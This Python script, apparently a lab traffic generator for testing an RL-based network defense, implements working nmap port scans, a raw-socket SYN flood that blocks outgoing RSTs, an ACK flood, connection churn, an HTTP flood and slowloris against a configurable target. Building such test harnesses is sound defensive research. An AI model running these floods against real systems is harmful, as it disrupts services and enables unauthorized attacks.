import argparse
import random
import socket
import subprocess
import threading
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor


# Cổng bị drop thì một lượt nmap -p 1-1000 kéo ~101 s (đo trên Kali), dài hơn phần chờ 15 s của lab.runner.
PORT_SCAN_HOST_TIMEOUT = "10s"


def run_port_scan(target: str, duration: int, ports: str):
    """Port Scan lặp lại bằng nmap trong khoảng thời gian duration."""
    print(f"[PORT_SCAN] Target={target} | Ports={ports} | Duration={duration}s")
    end_time = time.time() + duration
    rounds = 0
    while time.time() < end_time:
        rounds += 1
        cmd = ["nmap", "-sS", "-T4", "-Pn", "--host-timeout", PORT_SCAN_HOST_TIMEOUT, "-p", ports, target]
        scan = subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
        if scan.returncode != 0:
            raise SystemExit(f"[PORT_SCAN] nmap lỗi: {scan.stderr.decode('utf-8', 'replace').strip()}")
        if time.time() < end_time:
            time.sleep(1.0)
    print(f"[PORT_SCAN] Hoàn tất {rounds} lượt quét.")


# Chỉ sống trong network namespace của attacker, không đụng table của gateway.
# Biết nhưng chưa sửa (code review 2026-12-25, Thảo chọn bỏ qua): dùng chung 1 tên bảng cho mọi lần chạy.
# Hai tiến trình syn_flood chồng nhau (ví dụ lượt cũ bị kill chưa sạch) sẽ giẫm lên bảng của nhau. Sửa đúng
# cần liệt kê bảng theo tiền tố thay vì unblock_rst() chỉ xoá đúng 1 tên, và đó là việc unblock_rst() cố tình
# làm ở đầu main() để dọn bảng sót của lượt trước — chưa xảy ra trong thực tế nên để sau.
RST_TABLE = "saferl_synflood"


def block_rst(target: str, port: int):
    """Chặn RST đi ra tới đích. Không chặn thì kernel trả RST cho SYN-ACK và giải phóng kết nối nửa mở ngay."""
    rules = f"""table inet {RST_TABLE} {{
  chain out {{
    type filter hook output priority 0;
    ip daddr {target} tcp dport {port} tcp flags & rst == rst drop
  }}
}}
"""
    result = subprocess.run(["nft", "-f", "-"], input=rules.encode(), stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    if result.returncode != 0:
        raise SystemExit(f"[SYN_FLOOD] Không chặn được RST: {result.stderr.decode('utf-8', 'replace').strip()}")


def unblock_rst():
    """Gỡ rule chặn RST (kể cả rule còn sót khi lượt trước bị kill). Không có rule thì thôi."""
    try:
        subprocess.run(["nft", "delete", "table", "inet", RST_TABLE],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except FileNotFoundError:
        pass


def _tcp_checksum(src_ip: bytes, dst_ip: bytes, tcp_hdr: bytes) -> int:
    import struct
    pseudo = struct.pack("!4s4sBBH", src_ip, dst_ip, 0, 6, len(tcp_hdr))
    data = pseudo + tcp_hdr
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack(f"!{len(data)//2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def run_syn_flood(target: str, port: int, duration: int, rate: int):
    """SYN Flood có kiểm soát tốc độ (gói/giây) bằng raw TCP socket (khởi động <0.1s, nhẹ CPU)."""
    import struct

    print(f"[SYN_FLOOD] Target={target}:{port} | Rate~{rate} pkt/s | Duration={duration}s", flush=True)
    # Determine local source IP toward target
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    probe.connect((target, port))
    src_ip_str = probe.getsockname()[0]
    probe.close()

    src_ip = socket.inet_aton(src_ip_str)
    dst_ip = socket.inet_aton(target)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)

    end_time = time.time() + duration
    interval = 1.0 / max(1, rate)
    sent = 0
    send_error = None

    try:
        block_rst(target, port)
        while time.time() < end_time:
            t0 = time.perf_counter()
            sport = random.randint(1024, 65535)
            seq = random.randint(0, 2**32 - 1)
            # TCP header: sport, dport, seq, ack=0, offset=5 (20B), flags=SYN (0x02), win=64240, cksum=0, urg=0
            tcp_hdr_no_cksum = struct.pack("!HHLLBBHHH", sport, port, seq, 0, (5 << 4), 0x02, 64240, 0, 0)
            cksum = _tcp_checksum(src_ip, dst_ip, tcp_hdr_no_cksum)
            tcp_hdr = struct.pack("!HHLLBBHHH", sport, port, seq, 0, (5 << 4), 0x02, 64240, cksum, 0)
            try:
                sock.sendto(tcp_hdr, (target, 0))
                sent += 1
            except OSError as e:
                send_error = e  # lỗi lẻ thì bắn tiếp, không gửi được gói nào thì báo ở cuối
            elapsed = time.perf_counter() - t0
            if elapsed < interval:
                time.sleep(interval - elapsed)
    finally:
        sock.close()
        unblock_rst()

    if not sent:
        raise SystemExit(f"[SYN_FLOOD] Không gửi được gói nào: {send_error}")
    print(f"[SYN_FLOOD] Đã gửi tổng cộng {sent} gói SYN.", flush=True)


def run_ack_flood(target: str, port: int, duration: int, rate: int):
    """ACK Flood: gửi gói TCP cờ ACK thuần, không có SYN trước (raw socket, không bắt tay). Khác
    syn_flood: không cần chặn RST, vì không có kết nối nào ở phía mình để kernel tự huỷ (đích sẽ tự
    trả RST cho địa chỉ ảo, phía mình bỏ qua gói đó). Mục tiêu: đẩy pkt_rate lên cao mà không tạo
    kết nối mới nào (new_conn_rate không đổi), kiểm tra shield có bỏ sót tấn công kiểu này không, vì
    StaticRulesPolicy/MockPPOPolicy hiện dựa nhiều vào ngưỡng kết nối mới (mở rộng OOD, SPEC §2,
    không dùng để trả lời RQ)."""
    import struct

    print(f"[ACK_FLOOD] Target={target}:{port} | Rate~{rate} pkt/s | Duration={duration}s", flush=True)
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    probe.connect((target, port))
    src_ip_str = probe.getsockname()[0]
    probe.close()

    src_ip = socket.inet_aton(src_ip_str)
    dst_ip = socket.inet_aton(target)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)

    end_time = time.time() + duration
    interval = 1.0 / max(1, rate)
    sent = 0
    send_error = None

    try:
        while time.time() < end_time:
            t0 = time.perf_counter()
            sport = random.randint(1024, 65535)
            seq = random.randint(0, 2**32 - 1)
            ack = random.randint(0, 2**32 - 1)
            # TCP header: sport, dport, seq, ack, offset=5 (20B), flags=ACK (0x10), win=64240, cksum=0, urg=0
            tcp_hdr_no_cksum = struct.pack("!HHLLBBHHH", sport, port, seq, ack, (5 << 4), 0x10, 64240, 0, 0)
            cksum = _tcp_checksum(src_ip, dst_ip, tcp_hdr_no_cksum)
            tcp_hdr = struct.pack("!HHLLBBHHH", sport, port, seq, ack, (5 << 4), 0x10, 64240, cksum, 0)
            try:
                sock.sendto(tcp_hdr, (target, 0))
                sent += 1
            except OSError as e:
                send_error = e
            elapsed = time.perf_counter() - t0
            if elapsed < interval:
                time.sleep(interval - elapsed)
    finally:
        sock.close()

    if not sent:
        raise SystemExit(f"[ACK_FLOOD] Không gửi được gói nào: {send_error}")
    print(f"[ACK_FLOOD] Đã gửi tổng cộng {sent} gói ACK.", flush=True)


def run_conn_churn(target: str, port: int, duration: int, concurrency: int):
    """Connection churn: mở rồi đóng ngay một kết nối TCP đầy đủ (bắt tay xong, không gửi payload),
    lặp lại liên tục ở nhiều luồng. Nhắm vào bảng conntrack của gateway/kernel thay vì CPU xử lý HTTP
    của web — khác cơ chế với http_flood (CPU-bound) và syn_flood (nửa mở, không bao giờ
    hoàn tất bắt tay) (mở rộng OOD, SPEC §2, không dùng để trả lời RQ)."""
    print(f"[CONN_CHURN] Target={target}:{port} | Workers={concurrency} | Duration={duration}s", flush=True)
    end_time = time.time() + duration
    stats = {"opened": 0, "fail": 0, "error": None}
    lock = threading.Lock()

    def worker():
        while time.time() < end_time:
            try:
                sock = socket.create_connection((target, port), timeout=2)
                sock.close()
                with lock:
                    stats["opened"] += 1
            except OSError as e:
                with lock:
                    stats["fail"] += 1
                    stats["error"] = e

    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        futures = [pool.submit(worker) for _ in range(concurrency)]
        for f in futures:
            f.result()

    if not stats["opened"]:
        raise SystemExit(f"[CONN_CHURN] Không mở được kết nối nào: {stats['error']}")
    print(f"[CONN_CHURN] Hoàn tất | Mở+đóng: {stats['opened']} | Lỗi: {stats['fail']}")


def _reached(e: Exception) -> bool:
    """Web đã nhận được request (khác với không gửi được gì tới nó): trả lời lỗi (HTTPError), quá tải nên
    timeout, hoặc nhận rồi mới reset/đóng kết nối giữa chừng. Không tính: từ chối kết nối, không có đường
    tới đích, không phân giải được tên — những lỗi đó xảy ra trước khi gói tới được web."""
    if isinstance(e, urllib.error.HTTPError):
        return True
    reason = getattr(e, "reason", e)
    return isinstance(reason, (socket.timeout, ConnectionResetError, BrokenPipeError))


def run_http_flood(target: str, port: int, duration: int, concurrency: int):
    """HTTP Flood đa luồng nhắm vào endpoint /search (nặng nhất trên FastAPI)."""
    url = f"http://{target}:{port}/search?q=network"
    print(f"[HTTP_FLOOD] URL={url} | Workers={concurrency} | Duration={duration}s")
    end_time = time.time() + duration
    stats = {"ok": 0, "fail": 0, "reached": 0, "error": None}
    lock = threading.Lock()

    def worker():
        while time.time() < end_time:
            try:
                with urllib.request.urlopen(url, timeout=2) as resp:
                    resp.read()
                    with lock:
                        stats["ok"] += 1
                        stats["reached"] += 1
            except Exception as e:
                with lock:
                    stats["fail"] += 1
                    stats["error"] = e
                    if _reached(e):
                        stats["reached"] += 1

    # Dựng opener một lần: nếu không, mỗi luồng tự dựng ở request đầu, tốn CPU và làm chậm khởi động.
    urllib.request.install_opener(urllib.request.build_opener())

    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        futures = [pool.submit(worker) for _ in range(concurrency)]
        for f in futures:
            f.result()

    if not stats["reached"]:
        raise SystemExit(f"[HTTP_FLOOD] Không request nào tới được web: {stats['error']}")
    print(f"[HTTP_FLOOD] Hoàn tất | Thành công: {stats['ok']} | Lỗi/Timeout: {stats['fail']}")


def run_slowloris(target: str, port: int, duration: int, concurrency: int):
    """Slowloris: mở nhiều kết nối, không bao giờ gửi \\r\\n\\r\\n kết thúc header, giữ chỗ của web
    (mở rộng OOD, SPEC §2, không dùng để trả lời RQ)."""
    print(f"[SLOWLORIS] Target={target}:{port} | Connections={concurrency} | Duration={duration}s")
    end_time = time.time() + duration
    stats = {"opened": 0, "alive": 0, "error": None}
    lock = threading.Lock()

    def hold_one():
        try:
            sock = socket.create_connection((target, port), timeout=4)
        except OSError as e:
            with lock:
                stats["error"] = e
            return
        with lock:
            stats["opened"] += 1
        try:
            sock.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\nHost: {target}\r\n".encode())
            while time.time() < end_time:
                time.sleep(5.0)
                sock.send(f"X-a: {random.randint(0, 99999)}\r\n".encode())  # header rác giữ kết nối, không kết thúc request
            with lock:
                stats["alive"] += 1
        except OSError as e:
            with lock:
                stats["error"] = e
        finally:
            sock.close()

    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        futures = [pool.submit(hold_one) for _ in range(concurrency)]
        for f in futures:
            f.result()

    if not stats["opened"]:
        raise SystemExit(f"[SLOWLORIS] Không mở được kết nối nào: {stats['error']}")
    print(f"[SLOWLORIS] Hoàn tất | Mở được: {stats['opened']} | Còn giữ tới cuối: {stats['alive']}")


def main():
    parser = argparse.ArgumentParser(description="SafeRL-Shield Lab Attack Runner")
    parser.add_argument("--type", required=True,
                         choices=["port_scan", "syn_flood", "http_flood", "slowloris",
                                  "ack_flood", "conn_churn"])
    parser.add_argument("--target", default="10.10.2.10", help="IP Web Server")
    parser.add_argument("--port", type=int, default=80, help="Cổng đích (cho syn_flood/http_flood/slowloris/ack_flood/conn_churn)")
    parser.add_argument("--ports", default="1-1000", help="Dải cổng (cho port_scan)")
    parser.add_argument("--duration", type=int, default=30, help="Thời gian chạy (giây)")
    parser.add_argument("--rate", type=int, default=50, help="Số gói/giây (cho syn_flood/ack_flood)")
    parser.add_argument("--concurrency", type=int, default=20,
                         help="Số luồng/kết nối (cho http_flood/slowloris/conn_churn)")
    parser.add_argument("--seed", type=int, default=None, help="seed của random (cổng nguồn, seq, tham số rác)")
    args = parser.parse_args()
    if args.seed is not None:
        random.seed(args.seed)

    unblock_rst()
    if args.type == "port_scan":
        run_port_scan(args.target, args.duration, args.ports)
    elif args.type == "syn_flood":
        run_syn_flood(args.target, args.port, args.duration, args.rate)
    elif args.type == "http_flood":
        run_http_flood(args.target, args.port, args.duration, args.concurrency)
    elif args.type == "slowloris":
        run_slowloris(args.target, args.port, args.duration, args.concurrency)
    elif args.type == "ack_flood":
        run_ack_flood(args.target, args.port, args.duration, args.rate)
    elif args.type == "conn_churn":
        run_conn_churn(args.target, args.port, args.duration, args.concurrency)


if __name__ == "__main__":
    main()
